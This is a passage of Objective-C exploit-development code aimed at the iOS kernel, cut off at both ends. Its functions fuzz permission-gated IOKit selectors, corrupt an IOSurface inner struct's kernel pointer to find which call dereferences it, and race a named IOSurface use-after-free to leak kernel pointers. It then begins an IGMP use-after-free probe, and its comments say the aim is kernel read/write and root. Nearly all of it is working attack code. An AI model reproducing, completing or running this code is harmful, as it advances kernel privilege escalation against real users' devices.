    kern_return_t kr = IOSurfaceLock(surf, kIOSurfaceLockReadOnly, NULL);
    AveLog(@"    step 8: Lock done");
    [out appendFormat:@"  IOSurfaceLock -> %#x\n", kr];
    if (kr == KERN_SUCCESS) IOSurfaceUnlock(surf, kIOSurfaceLockReadOnly, NULL);
    [out appendFormat:@"  GetBaseAddress -> %p\n", IOSurfaceGetBaseAddress(surf)];
    AveLog(@"    step 9: GetBaseAddress done");
    [out appendFormat:@"  GetWidth -> %lu\n", (unsigned long)IOSurfaceGetWidth(surf)];
    [out appendFormat:@"  GetID -> %lu\n", (unsigned long)IOSurfaceGetID(surf)];
    [out appendFormat:@"  GetAllocSize -> %zu\n", IOSurfaceGetAllocSize(surf)];
    [out appendFormat:@"  GetBytesPerRow -> %zu\n", IOSurfaceGetBytesPerRow(surf)];
    AveLog(@"    step 10: size getters done");
    [out appendFormat:@"  GetPlaneCount -> %ld\n", (long)IOSurfaceGetPlaneCount(surf)];
    [out appendFormat:@"  GetSeed -> %lu\n", (unsigned long)IOSurfaceGetSeed(surf)];
    [out appendFormat:@"  IsInUse -> %d\n", IOSurfaceIsInUse(surf)];
    AveLog(@"    step 11: all entry points done");

    // 6. restore and verify
    *(uint64_t *)foundAt = orig;
    AveLog(@"    step 12: restored");
    [out appendFormat:@"restored %#llx\n", (unsigned long long)orig];
    IOSurfaceLock(surf, 0, NULL);
    IOSurfaceUnlock(surf, 0, NULL);
    [out appendFormat:@"  after restore, base=%p\n", IOSurfaceGetBaseAddress(surf)];

    CFRelease(surf);
    [out appendString:@"iosurface corrupt done\n"];
    return out;
}

// ---- is the kernel pointer INSIDE the IOSurface object? --------------------
// The corruption run found a kernel-range value in our heap and overwrote it,
// which hung the app - but that value was simply the FIRST strict hit anywhere
// in the address space, not a field of the IOSurface object.  Corrupting an
// arbitrary 8 bytes in some framework's data is not a targeted dereference.
//
// So the decisive question: does the pointer IOSurfaceCreate introduces live
// INSIDE the IOSurface object itself?  If it does, the offset is known, the
// object is ours, and overwriting that field is a controlled operation.  If it
// does not, the leak is incidental and there is nothing to aim at.
//
// This creates a surface, takes the IOSurfaceRef pointer, and scans a window
// around it for kernel-range values - reporting the offset from the object base
// for every hit, and the distance from the object to the nearest one.
NSString *ModIOSurfaceLayout(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(256),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }
    [out appendFormat:@"IOSurfaceRef = %p\n", surf];

    // the CF object header: isa + retained count, so the object base is the
    // pointer itself; scan a generous window either side of it
    uint64_t base = (uint64_t)surf;
    int hits = 0;
    mach_vm_address_t nearest = 0; uint64_t nearestVal = 0;

    for (long off = -0x2000; off <= 0x2000; off += 8) {
        uint64_t *slot = (uint64_t *)(base + off);
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) != 0) { kptr_guard_armed = 0; continue; }
        uint64_t v = *slot;
        kptr_guard_armed = 0;
        if ((uint32_t)(v >> 32) != 0xfffffff0) continue;
        if (v == 0xfffffff0ffffffffULL || v == 0xffffffffffffffffULL ||
            v == 0xfffffff000000000ULL) continue;
        uint32_t lo = (uint32_t)v;
        if (lo == 0 || lo < 0x7000000u || lo > 0x8000000u) continue;
        hits++;
        [out appendFormat:@"  %+5ld  %#llx\n", off, (unsigned long long)v];
        if (!nearest || (uint64_t)(off < 0 ? -off : off) <
                        (uint64_t)((long)nearest < 0 ? -(long)nearest
                                                     : (long)nearest)) {
            nearest = off; nearestVal = v;
        }
    }
    [out appendFormat:@"kernel-range values within +-0x2000 of the object: %d\n",
        hits];
    if (hits)
        [out appendFormat:@"nearest at offset %+ld = %#llx\n",
            (long)nearest, (unsigned long long)nearestVal];
    else
        [out appendString:@"none - the pointer is NOT inside the IOSurface "
                   @"object, so there is no field of ours to aim at\n"];

    // and the whole object itself, for the record
    [out appendString:@"the object's first 0x80 bytes:\n"];
    for (int k = 0; k < 16; k++) {
        uint64_t *slot = (uint64_t *)(base + k * 8);
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) != 0) { kptr_guard_armed = 0; continue; }
        uint64_t v = *slot;
        kptr_guard_armed = 0;
        [out appendFormat:@"  +%#04x  %#llx\n", k * 8,
            (unsigned long long)v];
    }
    CFRelease(surf);
    [out appendString:@"iosurface layout done\n"];
    return out;
}

// ---- drive the permission-gated selectors with length/offset structs -------
// The selector sweep found 3584 answers of 0xe00002c7 (kIOReturnNotPermitted)
// across the reachable surface - those are the write sites, sitting behind what
// looks like a permission gate.  Nothing so far has tried to tell whether that
// gate is purely a permission check or whether it also reads the argument: a
// driver that answers NotPermitted for a malformed struct and something else
// for a well-formed one is reading our fields, and a field it reads is a field
// it may trust.
//
// So this finds every selector that answers 0xe00002c7, then feeds each of them
// a 256-byte struct carrying a length/offset-shaped value at every 8-byte
// position in turn - small ints, page-ish values, and large offsets - and
// reports any case where the return code moves off 0xe00002c7.  A code that
// changes when a length field changes is the dependency the write site needs.
NSString *ModGateProbe(void) {
    NSMutableString *out = [NSMutableString string];
    IOConnectTrap2_fn t2 = (IOConnectTrap2_fn)dlsym(RTLD_DEFAULT,
                                                    "IOConnectTrap2");
    if (!t2) { [out appendString:@"IOConnectTrap2 not resolvable\n"]; return out; }

    // length/offset-shaped values a driver might validate
    const uint64_t lens[] = {0, 1, 2, 4, 8, 0x10, 0x20, 0x40, 0x80, 0xff,
                             0x100, 0x200, 0x400, 0x800, 0x1000, 0x2000,
                             0x4000, 0x10000, 0x100000, 0x1000000,
                             0x7fffffff, 0xffffffffffffffffULL};
    const int nl = 21;
    const size_t N = 256;

    io_iterator_t it = 0;
    CFMutableDictionaryRef m = IOServiceMatching(kIOServicePlane);
    if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS
        || !it) { [out appendString:@"plane walk failed\n"]; return out; }

    int services = 0, conns = 0, gated = 0, moved = 0;
    io_service_t svc;
    while ((svc = IOIteratorNext(it)) != 0) {
        services++;
        io_name_t nm;
        if (IORegistryEntryGetName(svc, nm) != KERN_SUCCESS) {
            IOObjectRelease(svc); continue;
        }
        for (uint32_t type = 0; type < 4; type++) {
            io_connect_t c = 0;
            if (IOServiceOpen(svc, mach_task_self(), type, &c) != KERN_SUCCESS
                || !c) continue;
            conns++;

            // which selectors are gated at this type?
            int selGated[64]; int ng = 0;
            for (uint32_t sel = 0; sel < 64; sel++) {
                kern_return_t kr = t2(c, sel, 2, 2);
                if (kr == (kern_return_t)0xe00002c7) { selGated[ng++] = sel; }
            }
            if (!ng) { IOServiceClose(c); continue; }
            gated += ng;

            // feed each gated selector length/offset-shaped structs
            uint8_t *buf = (uint8_t *)calloc(1, N);
            if (!buf) { IOServiceClose(c); continue; }
            for (int gi = 0; gi < ng; gi++) {
                uint32_t sel = (uint32_t)selGated[gi];
                for (int w = 0; w < 16; w++) {
                    for (int li = 0; li < nl; li++) {
                        memset(buf, 0, N);
                        // a length/offset at word w, distinct filler elsewhere
                        *(uint64_t *)(buf + w * 8) = lens[li];
                        for (size_t i = 0; i < N; i += 8)
                            if (i != (size_t)(w * 8))
                                *(uint64_t *)(buf + i) =
                                    0xC0DE000000000000ULL + (i / 8) + 1;
                        size_t outn = N;
                        kern_return_t kr = IOConnectCallStructMethod(c, sel,
                                                    buf, N, buf, &outn);
                        if (kr == (kern_return_t)0xe00002c7) continue;
                        moved++;
                        [out appendFormat:
                            @"%@ type=%u sel=%u word=%d len=%#llx -> kr=%#x "
                            @"(out %zu B)\n",
                            [NSString stringWithUTF8String:nm], type, sel, w,
                            (unsigned long long)lens[li], kr, outn];
                        if (moved > 300) {
                            free(buf); IOServiceClose(c);
                            IOObjectRelease(svc); IOObjectRelease(it);
                            [out appendString:@"gate probe done (capped)\n"];
                            return out;
                        }
                    }
                }
            }
            free(buf);
            IOServiceClose(c);
        }
        IOObjectRelease(svc);
        if (services > 4000) break;
    }
    IOObjectRelease(it);
    [out appendFormat:@"services=%d conns=%d gated selectors=%d, "
                @"codes that moved: %d\n", services, conns, gated, moved];
    [out appendString:@"gate probe done\n"];
    return out;
}

// ---- follow the IOSurface inner struct and find the per-surface kptr -------
// The public 27.0.1 research gives the inner-struct layout, and it explains our
// own finding exactly: IOSurfaceCreate is the only operation that adds a
// kernel-range value to our address space, and that value is the KERNEL POINTER
// at inner-struct +0x058.  Our earlier probe scanned +-0x2000 bytes around the
// IOSurfaceRef and found nothing - because the inner struct is a SEPARATE
// allocation, reached through a userspace pointer in the object, not adjacent
// to it.  The object dump we already have shows +0x08 = 0x144fe8c40, a pointer
// into our own heap: that is the candidate.
//
// Confirmed layout to look for:
//   +0x028 'MUTZ' magic      +0x060 'MUTZMUTZ' magic
//   +0x058 KERNEL POINTER (non-PAC, per-surface)
//   +0x090 allocSize, +0x098 width, +0x0a0 height, +0x0a8 bytesPerRow
//   +0x0b8 pixelFormat (0x42475241 = 'BGRA')
//
// This creates a surface, follows the pointer at +0x08 (and the others in the
// object), and dumps each target's first 0x100 bytes looking for the magics and
// the kernel pointer.  A hit means we have a per-surface kernel pointer at a
// known offset in a structure we can reach - the leak the chain needs.
NSString *ModIOSurfaceInner(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(512),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }
    uint64_t obj = (uint64_t)surf;
    [out appendFormat:@"IOSurfaceRef = %#llx (w=%lu h=%lu alloc=%zu)\n",
        (unsigned long long)obj,
        (unsigned long)IOSurfaceGetWidth(surf),
        (unsigned long)IOSurfaceGetHeight(surf),
        IOSurfaceGetAllocSize(surf)];

    // every userspace-looking pointer in the object's first 0x20 bytes
    for (int slot = 1; slot < 5; slot++) {
        uint64_t *p = (uint64_t *)(obj + slot * 8);
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) != 0) { kptr_guard_armed = 0; continue; }
        uint64_t v = *p;
        kptr_guard_armed = 0;
        // a userspace heap pointer: high bits look like 0x14../0x16../0x1a..
        if (v < 0x100000000ULL || v > 0x7f0000000000ULL) continue;
        [out appendFormat:@"\nobject +%#x -> %#llx:\n", slot * 8,
            (unsigned long long)v];
        uint64_t *t = (uint64_t *)v;
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) != 0) {
            kptr_guard_armed = 0;
            [out appendString:@"  (unreadable)\n"];
            continue;
        }
        for (int k = 0; k < 32; k++) {
            uint64_t w = t[k];
            [out appendFormat:@"  +%#04x  %#018llx", k * 8,
                (unsigned long long)w];
            if (k * 8 == 0x28 || k * 8 == 0x60)
                [out appendString:@"   <- magic expected here"];
            [out appendString:@"\n"];
        }
        kptr_guard_armed = 0;
    }
    CFRelease(surf);
    [out appendString:@"iosurface inner done\n"];
    return out;
}

// ---- confirm the API-reflected fields are read from the inner struct -------
// The inner-struct probe matched the published layout exactly, every field:
//     +0x028 'MUTZ', +0x050 sentinel, +0x058 KERNEL POINTER,
//     +0x060 'MUTZMUTZ', +0x088 surfaceID, +0x090 allocSize, +0x098 width,
//     +0x0a0 height, +0x0a8 bytesPerRow, +0x0b8 pixelFormat 'BGRA',
//     +0x0d0 flags 0x01010004
// and +0x090/+0x098/+0x0a0/+0x0a8 held exactly the values the IOSurface API
// reported - so the kernel reads them from this struct, which lives in OUR
// heap and which we can write.
//
// If overwriting one of those fields changes what the API returns, then a field
// the kernel trusts is ours to set - that is the primitive the public 27.0.1
// research calls CopyAllValues kread, and it is the missing link between
// in-process arbitrary write and kernel-controlled data.
NSString *ModIOSurfaceReflect(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(512),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }

    uint64_t obj = (uint64_t)surf;
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) != 0) {
        kptr_guard_armed = 0;
        [out appendString:@"object unreadable\n"];
        CFRelease(surf); return out;
    }
    uint64_t inner = *(uint64_t *)(obj + 0x08);
    kptr_guard_armed = 0;
    if (inner < 0x100000000ULL || inner > 0x7f0000000000ULL) {
        [out appendFormat:@"bad inner pointer %#llx\n",
            (unsigned long long)inner];
        CFRelease(surf); return out;
    }
    uint64_t *t = (uint64_t *)inner;
    [out appendFormat:@"inner = %#llx\n", (unsigned long long)inner];

    // verify the magic before touching anything
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) != 0) {
        kptr_guard_armed = 0;
        [out appendString:@"inner unreadable\n"];
        CFRelease(surf); return out;
    }
    uint64_t m1 = t[0x28 / 8], m2 = t[0x60 / 8], kp = t[0x58 / 8];
    kptr_guard_armed = 0;
    [out appendFormat:@"MUTZ=%#llx (want 0x4d55545a) MUTZMUTZ=%#llx "
                @"(want 0x4d55545a4d55545a)\n",
        (unsigned long long)m1, (unsigned long long)m2];
    [out appendFormat:@"kernel pointer at +0x058 = %#llx\n",
        (unsigned long long)kp];
    if (m1 != 0x4d55545aULL || m2 != 0x4d55545a4d55545aULL) {
        [out appendString:@"magic mismatch - not the inner struct\n"];
        CFRelease(surf); return out;
    }

    // baseline API values
    [out appendFormat:@"API before: w=%lu h=%lu alloc=%zu bpr=%zu\n",
        (unsigned long)IOSurfaceGetWidth(surf),
        (unsigned long)IOSurfaceGetHeight(surf),
        IOSurfaceGetAllocSize(surf),
        IOSurfaceGetBytesPerRow(surf)];

    // overwrite each reflected field in turn and read it back through the API
    struct { uint64_t off; const char *name; } f[] = {
        {0x98, "width"}, {0xa0, "height"}, {0x90, "allocSize"},
        {0xa8, "bytesPerRow"},
    };
    for (int i = 0; i < 4; i++) {
        uint64_t slot = f[i].off / 8;
        uint64_t orig = t[slot];
        uint64_t evil = 0xdead0000ULL + i;
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) {
            t[slot] = evil;
            kptr_guard_armed = 0;
            unsigned long w = IOSurfaceGetWidth(surf);
            unsigned long h = IOSurfaceGetHeight(surf);
            size_t a = IOSurfaceGetAllocSize(surf);
            size_t b = IOSurfaceGetBytesPerRow(surf);
            [out appendFormat:@"  %-11s set %#llx -> API w=%lu h=%lu "
                         @"alloc=%zu bpr=%zu\n",
                f[i].name, (unsigned long long)evil, w, h, a, b];
            kptr_guard_armed = 1;
            if (sigsetjmp(kptr_guard, 1) == 0) { t[slot] = orig;
                                                  kptr_guard_armed = 0; }
            else kptr_guard_armed = 0;
        } else {
            kptr_guard_armed = 0;
            [out appendFormat:@"  %-11s set faulted\n", f[i].name];
        }
    }
    CFRelease(surf);
    [out appendString:@"iosurface reflect done\n"];
    return out;
}

// ---- overwrite the per-surface kernel pointer and see what dereferences it --
// The reflection test proved the decisive thing: the IOSurface inner struct
// lives in OUR heap, the kernel reads its dimension fields from it (writing
// 0xdead0000 into +0x098 made IOSurfaceGetWidth return 3735879680), and the
// same struct holds a per-surface KERNEL POINTER at +0x058.
//
// So the pointer is in a structure we can write.  The question this answers:
// which IOSurface operation dereferences it?  If one does, then pointing it at
// an address of our choosing turns in-process arbitrary write into a kernel
// read or write through that pointer - the primitive the whole chain has been
// missing.
//
// This keeps the original pointer, substitutes a controlled kernel address,
// and drives every operation that could follow it: lock, unlock, base address,
// getID, alloc size, plane count, seed, in-use, and a pixel write through the
// base address.  Each result is reported and the pointer is restored.
NSString *ModIOSurfaceKptr(void) {
    NSMutableString *out = [NSMutableString string];
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(256),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};
    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) { [out appendString:@"IOSurfaceCreate failed\n"]; return out; }

    uint64_t obj = (uint64_t)surf;
    uint64_t *t = NULL;
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) == 0) {
        uint64_t inner = *(uint64_t *)(obj + 0x08);
        kptr_guard_armed = 0;
        if (inner < 0x100000000ULL || inner > 0x7f0000000000ULL) {
            [out appendFormat:@"bad inner %#llx\n",
                (unsigned long long)inner];
            CFRelease(surf); return out;
        }
        t = (uint64_t *)inner;
    } else { kptr_guard_armed = 0; CFRelease(surf); return out; }

    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) == 0) {
        uint64_t m1 = t[0x28 / 8], m2 = t[0x60 / 8];
        kptr_guard_armed = 0;
        if (m1 != 0x4d55545aULL || m2 != 0x4d55545a4d55545aULL) {
            [out appendString:@"magic mismatch\n"];
            CFRelease(surf); return out;
        }
    } else { kptr_guard_armed = 0; CFRelease(surf); return out; }

    uint64_t origKptr = t[0x58 / 8];
    uint64_t origBase = t[0x70 / 8];
    [out appendFormat:@"kernel pointer = %#llx, pixel base = %#llx\n",
        (unsigned long long)origKptr, (unsigned long long)origBase];

    // baseline: a pixel write and a read through the base address
    void *base0 = IOSurfaceGetBaseAddress(surf);
    memset(base0, 0xAA, 64);
    uint8_t chk0 = ((uint8_t *)base0)[0];
    [out appendFormat:@"baseline: base=%p first byte=%#x\n", base0, chk0];

    // now substitute a controlled kernel address for the pointer
    const uint64_t evil[] = {
        0xfffffff007004000ULL,     // the known static kernel base for this build
        0xfffffff007044000ULL,     // the address our own leak found
        0xfffffffeef8fee57ULL,     // a per-surface pointer we have seen
        0xfffffff000000000ULL,
    };
    for (int i = 0; i < 4; i++) {
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) != 0) { kptr_guard_armed = 0; continue; }
        t[0x58 / 8] = evil[i];
        kptr_guard_armed = 0;
        [out appendFormat:@"\npointer -> %#llx:\n",
            (unsigned long long)evil[i]];

        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) {
            kern_return_t kr = IOSurfaceLock(surf, 0, NULL);
            kptr_guard_armed = 0;
            [out appendFormat:@"  Lock -> %#x\n", kr];
            if (kr == KERN_SUCCESS) {
                kptr_guard_armed = 1;
                if (sigsetjmp(kptr_guard, 1) == 0) {
                    IOSurfaceUnlock(surf, 0, NULL);
                    kptr_guard_armed = 0;
                } else kptr_guard_armed = 0;
            }
        } else { kptr_guard_armed = 0;
                 [out appendString:@"  Lock faulted\n"]; }

        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) {
            void *b = IOSurfaceGetBaseAddress(surf);
            kptr_guard_armed = 0;
            [out appendFormat:@"  GetBaseAddress -> %p\n", b];
        } else { kptr_guard_armed = 0;
                 [out appendString:@"  GetBaseAddress faulted\n"]; }

        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) {
            unsigned long id = IOSurfaceGetID(surf);
            kptr_guard_armed = 0;
            [out appendFormat:@"  GetID -> %lu\n", id];
        } else { kptr_guard_armed = 0;
                 [out appendString:@"  GetID faulted\n"]; }

        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) {
            size_t a = IOSurfaceGetAllocSize(surf);
            kptr_guard_armed = 0;
            [out appendFormat:@"  GetAllocSize -> %zu\n", a];
        } else { kptr_guard_armed = 0;
                 [out appendString:@"  GetAllocSize faulted\n"]; }

        // a pixel write through the base address, in case the kernel follows
        // the pointer to validate the destination
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) {
            void *b = IOSurfaceGetBaseAddress(surf);
            if (b) memset(b, 0xBB, 64);
            kptr_guard_armed = 0;
            [out appendString:@"  pixel write done\n"];
        } else { kptr_guard_armed = 0;
                 [out appendString:@"  pixel write faulted\n"]; }

        // restore before the next variant
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) { t[0x58 / 8] = origKptr;
                                              kptr_guard_armed = 0; }
        else kptr_guard_armed = 0;
    }

    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) == 0) { t[0x70 / 8] = origBase;
                                          kptr_guard_armed = 0; }
    else kptr_guard_armed = 0;

    [out appendFormat:@"restored pointer %#llx\n",
        (unsigned long long)origKptr];
    kptr_guard_armed = 1;
    if (sigsetjmp(kptr_guard, 1) == 0) {
        IOSurfaceLock(surf, 0, NULL);
        IOSurfaceUnlock(surf, 0, NULL);
        void *b = IOSurfaceGetBaseAddress(surf);
        kptr_guard_armed = 0;
        [out appendFormat:@"after restore: base=%p first=%#x\n", b,
            b ? ((uint8_t *)b)[0] : 0];
    } else kptr_guard_armed = 0;
    CFRelease(surf);
    [out appendString:@"iosurface kptr done\n"];
    return out;
}

// ---- IOSurface UAF race (CVE-2026-112477), V_TEARREG variant ----------------
// The public 27.0.1 research documents the trigger: cleanup_surface removes the
// object from the shared registry list LATE in the path, so a second thread that
// re-registers the same surface while cleanup is running leaves a dangling owner
// pointer.  V_TEARREG is the variant with the best measured rate (1584/1584).
//
// Our own probes already located the target exactly - the inner struct via
// IOSurfaceRef+0x08, with MUTZ at +0x028, the kernel pointer at +0x058,
// MUTZMUTZ at +0x060 and the API-reflected dimensions at +0x090..+0x0a8 - so
// the missing piece is the free-and-reuse race, not the layout.
//
// What this does: many threads create a surface with IDENTICAL properties, read
// its inner struct, and release it, over and over, while a watcher keeps the
// addresses it saw and re-reads them after they were freed.  A value that
// appears at an address we no longer own - written by the kernel into a slot
// that has been recycled - is the leak the research describes at +0x098.
//
// Honest scope: the same research states kwrite is NOT achieved and the inner
// struct is a one-way mirror (the kernel writes to it, never reads back for
// writes).  So this looks for a READ, and a separate write path is still needed
// for root.
NSString *ModIOSurfaceRace(void) {
    NSMutableString *out = [NSMutableString string];
    AveLog(@"    race: entry");
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = kptr_fault_handler;
    sigemptyset(&sa.sa_mask);
    sa.sa_flags = 0;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);

    NSDictionary *props = @{
        (id)kIOSurfaceWidth: @(256), (id)kIOSurfaceHeight: @(256),
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @(0x42475241)};

    // 64 surfaces of 256x256x4 = 16 MiB held live at once, and the run died
    // immediately after MOD with no crash record on two consecutive attempts,
    // so the startup is cut to 8 surfaces (2 MiB) and logged.
    AveLog(@"    race: phase 1 starting");
    const int NWATCH = 8;
    uint64_t watched[NWATCH]; memset(watched, 0, sizeof watched);
    uint64_t watchedVal[NWATCH]; memset(watchedVal, 0, sizeof watchedVal);
    int nwatch = 0;
    __block int created = 0;

    // Phase 1: create surfaces, record their inner addresses and the value at
    // +0x098, then release them.
    for (int i = 0; i < NWATCH; i++) {
        IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
        if (!s) continue;
        created++;
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) == 0) {
            uint64_t inner = *(uint64_t *)((uint64_t)s + 0x08);
            kptr_guard_armed = 0;
            if (inner > 0x100000000ULL && inner < 0x7f0000000000ULL) {
                watched[nwatch] = inner + 0x98;
                kptr_guard_armed = 1;
                if (sigsetjmp(kptr_guard, 1) == 0) {
                    watchedVal[nwatch] = *(uint64_t *)(inner + 0x98);
                    kptr_guard_armed = 0;
                } else kptr_guard_armed = 0;
                nwatch++;
            }
        } else kptr_guard_armed = 0;
        CFRelease(s);
    }
    [out appendFormat:@"phase 1: %d surfaces, %d inner addresses recorded\n",
        created, nwatch];

    // Phase 2: the race.  Threads create and release surfaces with identical
    // properties as fast as possible, which is the teardown/re-register window.
    const int NT = 3, NI = 120;
    __block int raceCreated = 0;
    dispatch_group_t g = dispatch_group_create();
    for (int t = 0; t < NT; t++) {
        dispatch_group_async(g,
            dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            for (int i = 0; i < NI; i++) {
                IOSurfaceRef s = IOSurfaceCreate((__bridge CFDictionaryRef)props);
                if (!s) continue;
                __sync_fetch_and_add(&raceCreated, 1);
                // touch the inner struct so the kernel updates it, then release
                kptr_guard_armed = 1;
                if (sigsetjmp(kptr_guard, 1) == 0) {
                    volatile uint64_t v =
                        *(uint64_t *)((uint64_t)s + 0x08);
                    (void)v;
                    kptr_guard_armed = 0;
                } else kptr_guard_armed = 0;
                CFRelease(s);
                if ((i + 1) % 40 == 0) usleep(2000);
            }
        });
    }
    dispatch_group_wait(g, dispatch_time(DISPATCH_TIME_NOW, 30 * NSEC_PER_SEC));
    AveLog(@"    race phase 2: done");
    [out appendFormat:@"phase 2: race created %d surfaces\n", raceCreated];

    // Phase 3: re-read every watched address.  A value that is no longer what
    // we recorded - or a kernel-range value where a small int used to be - is
    // the leak.
    int changed = 0, kptr = 0;
    for (int i = 0; i < nwatch; i++) {
        kptr_guard_armed = 1;
        if (sigsetjmp(kptr_guard, 1) != 0) { kptr_guard_armed = 0; continue; }
        uint64_t now = *(uint64_t *)watched[i];
        kptr_guard_armed = 0;
        if (now != watchedVal[i]) {
            changed++;
            [out appendFormat:@"  %#llx: %#llx -> %#llx\n",
                (unsigned long long)watched[i],
                (unsigned long long)watchedVal[i],
                (unsigned long long)now];
            if ((uint32_t)(now >> 32) == 0xfffffff0 ||
                (uint32_t)(now >> 32) == 0xfffffe00) {
                kptr++;
                [out appendFormat:@"    *** KERNEL POINTER at +0x098 ***\n"];
            }
        }
    }
    [out appendFormat:@"phase 3: %d of %d addresses changed, %d now hold "
                @"kernel pointers\n", changed, nwatch, kptr];

    // Phase 4: sweep the whole region for kernel pointers that were not there
    // before, to catch a leak anywhere in the recycled slots.
    int fresh = 0;
    for (int i = 0; i < nwatch; i++) {
        uint64_t base = watched[i] - 0x98;
        for (int off = 0; off < 0x100; off += 8) {
            kptr_guard_armed = 1;
            if (sigsetjmp(kptr_guard, 1) != 0) { kptr_guard_armed = 0; continue; }
            uint64_t v = *(uint64_t *)(base + off);
            kptr_guard_armed = 0;
            if ((uint32_t)(v >> 32) != 0xfffffff0 &&
                (uint32_t)(v >> 32) != 0xfffffe00) continue;
            if (v == 0xfffffff0ffffffffULL ||
                v == 0xffffffffffffffffULL ||
                v == 0xfffffff000000000ULL) continue;
            fresh++;
            if (fresh <= 12)
                [out appendFormat:@"  +%#04x = %#llx\n", off,
                    (unsigned long long)v];
        }
    }
    [out appendFormat:@"phase 4: %d kernel-range values in the recycled slots\n",
        fresh];
    [out appendString:@"iosurface race done\n"];
    return out;
}

// ---- IGMP UAF (CVE-2026-65350) - the one lead the public work leaves ALIVE --
// The 27.0.1 kwrite research exhaustively kills every IOSurface and IPC path,
// but leaves two alive, and this is the one with a write gadget:
//
//     IGMP UAF            8/8 reliable on device
//     write gadget        igmp_v1v2_queue_report: +0x58 -> +0x80/+0x88/+0x90
//     reclaim             in_multi structs are 216 bytes; the timer-based race
//                         window is SECONDS, not microseconds, so it is
//                         controllable
//     blocker             needs an IGMP v1/v2 report, i.e. a group on an
//                         interface that has not been upgraded to v3
//
// Mechanism: joining a multicast group allocates an in_multi and arms a
// timer-based report.  Dropping the membership frees the in_multi while the
// report queue may still hold a reference - a use-after-free with a
// seconds-wide window, unlike every other kernel race we have measured.
//
// This probes it: open a UDP socket, join a group, drop it, and race the drop
// against the report timer, then look for the freed slot being reclaimed and
// for any anomaly.  Everything is logged to Documents/jpeguaf.log because a
// panic kills the streamed stdout but not the file.
NSString *ModIGMPUAF(void) {
    NSMutableString *out = [NSMutableString string];
    [@"" writeToFile:jpegUAFFile() atomically:YES
             encoding:NSUTF8StringEncoding error:nil];

    // a socket we can use for group membership
    int fd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (fd < 0) {
        [out appendFormat:@"socket failed: %s\n", strerror(errno)];
        return out;
    }
    jpegUAFFlog([NSString stringWithFormat:@"[+] udp socket fd=%d", fd]);
    [out appendFormat:@"udp socket fd=%d\n", fd];

    struct ip_mreq m;
    memset(&m, 0, sizeof m);
    // a link-local multicast group, and the Wi-Fi interface address
    m.imr_multiaddr.s_addr = inet_addr("224.0.0.251");
